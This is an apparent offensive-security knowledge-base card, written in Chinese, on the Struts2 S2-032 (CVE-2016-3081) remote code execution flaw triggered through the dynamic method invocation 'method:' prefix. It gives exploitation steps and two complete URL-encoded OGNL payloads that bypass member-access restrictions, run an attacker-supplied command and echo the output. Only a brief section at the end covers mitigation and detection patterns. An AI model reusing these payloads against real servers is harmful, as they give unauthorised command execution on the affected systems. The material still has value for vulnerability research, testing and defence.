---
id: web-java-framework-struts2-s2-032-dmi-method-prefix-ognl-rce
title: Struts2 S2-032（CVE-2016-3081）：开启动态方法调用时 `?method:<OGNL>` 前缀把 method 值送进 OGNL 求值 RCE
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-032-dmi-method-prefix-ognl
tags:
- java
- struts2
- ognl
- rce
- cve-2016-3081
- dynamic-method-invocation
- dmi
cve:
- CVE-2016-3081
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: Struts 2.3.20 - Struts 2.3.28（2.3.20.3 和 2.3.24.3 除外）
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:44+08:00'
  notes: 已对照原文全文核对：影响版本 2.3.20-2.3.28（除 2.3.20.3、2.3.24.3）、需开启 DMI、?method:<OGNL> 两条 Scanner 回显 PoC 与原文一致
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-032-dmi-method-prefix-ognl-rce/
draft: false
kb_aliases:
- S2-032
- CVE-2016-3081
- Struts2 动态方法调用 OGNL
- 'method: OGNL'
- DMI OGNL 注入
- method:execute
---

## 一句话结论

Struts2 开启 `struts.enable.DynamicMethodInvocation` 时可用 `?method:<OGNL>` 指定要调用的方法（如 `method:execute`），`method:` 后面直接写 OGNL 表达式即可在 `ognlUtil.getValue(methodName + "()")` 处被求值，执行任意命令并回显。

## 原理

- 动态方法调用（DMI）：`?method:execute` 指定调用 action 的 execute 方法（execute 是 struts2 中默认的 action 调用方法）；`method:` 后面的内容进入 ActionMapping.method，最终被 OGNL 求值——在 `method:` 后面加要执行的 OGNL 表达式即可执行任意代码。
- 需要开启动态方法调用（`struts.enable.DynamicMethodInvocation=true`）。
- 漏洞版本（原文）：Struts 2.3.20 - Struts 2.3.28（2.3.20.3 和 2.3.24.3 除外）。
- payload 结构：`#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 覆盖成员访问；`#res=@org.apache.struts2.ServletActionContext@getResponse()`、`#res.setCharacterEncoding(#parameters.encoding[0])`、`#w=#res.getWriter()` 取得响应 writer；`new java.util.Scanner(@java.lang.Runtime@getRuntime().exec(#parameters.cmd[0]).getInputStream()).useDelimiter(#parameters.pp[0])` 读命令输出，`#w.print(#str),#w.close()` 回显；结尾 `1?#xx:#request.toString` 作为表达式返回值。
- 与 S2-033/S2-037 同源（ActionProxy getMethod → OGNL），见关联卡。

## 触发条件

- Struts2 2.3.20 - 2.3.28（除 2.3.20.3、2.3.24.3），且 `struts.enable.DynamicMethodInvocation=true`。
- 目标存在任意 `.action` 入口。
- WAF 未拦截 `method:` 后 OGNL 特征（URL 编码的 `#`、`@`、括号等）。

## 利用步骤

1. 找任意 `.action` 路径（原文 `memoindex.action`）。
2. 构造 `?method:<urlencoded OGNL>&cmd=<命令>&...` 请求（见 PoC）。
3. 响应中回显命令输出。

## PoC

原文 PoC 1（Scanner 读输出）：

```text
/memoindex.action?method:%23_memberAccess%3d@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,%23res%3d%40org.apache.struts2.ServletActionContext%40getResponse(),%23res.setCharacterEncoding(%23parameters.encoding%5B0%5D),%23w%3d%23res.getWriter(),%23s%3dnew+java.util.Scanner(@java.lang.Runtime@getRuntime().exec(%23parameters.cmd%5B0%5D).getInputStream()).useDelimiter(%23parameters.pp%5B0%5D),%23str%3d%23s.hasNext()%3f%23s.next()%3a%23parameters.ppp%5B0%5D,%23w.print(%23str),%23w.close(),1?%23xx:%23request.toString&pp=%5C%5CA&ppp=%20&encoding=UTF-8&cmd=id
```

原文 PoC 2（另一条变量写法）：

```text
/memoindex.action?method:%23_memberAccess%3D%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS%2C%23res%3D%40org.apache.struts2.ServletActionContext%40getResponse()%2C%23res.setCharacterEncoding(%23parameters.encoding%5B0%5D)%2C%23w%3D%23res.getWriter()%2C%23a%3Dnew%20java.util.Scanner(%40java.lang.Runtime%40getRuntime().exec(%23parameters.cmd%5B0%5D).getInputStream()).useDelimiter(%23parameters.d%5B0%5D)%2C%23str%3D%23a.hasNext()%3F%23a.next()%3A%23parameters.dd%5B0%5D%2C%23w.print(%23str)%2C%23w.close()%2C%23request.toString&cmd=whoami&dd=%20&d=____A&encoding=UTF-8
```

原文未在本库环境复跑。

## 变体与关联

- 同源 DMI OGNL：[[web-java-framework-struts2-s2-033-s2-037-rest-dmi-ognl-rce]]（REST 插件 `!`/路径段分支）；泛化卡：[[web-java-framework-struts2-actionproxy-ognl-injection]]。
- 沙箱/成员访问覆盖：[[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]、[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]。
- CVE 公开映射：S2-032 = CVE-2016-3081（原文未写 CVE，按公告映射）。
- 边界：DMI 关闭时失效；2.3.20.3 / 2.3.24.3 已修复。

## 检测与防御

- 关闭 `struts.enable.DynamicMethodInvocation`（默认应关），升级到修复版本。
- 检测：请求参数出现 `method:` 后跟 `%23`、`@ognl`、`Runtime`、`#_memberAccess` 等 OGNL 特征，或 `method:` 后跟长表达式。
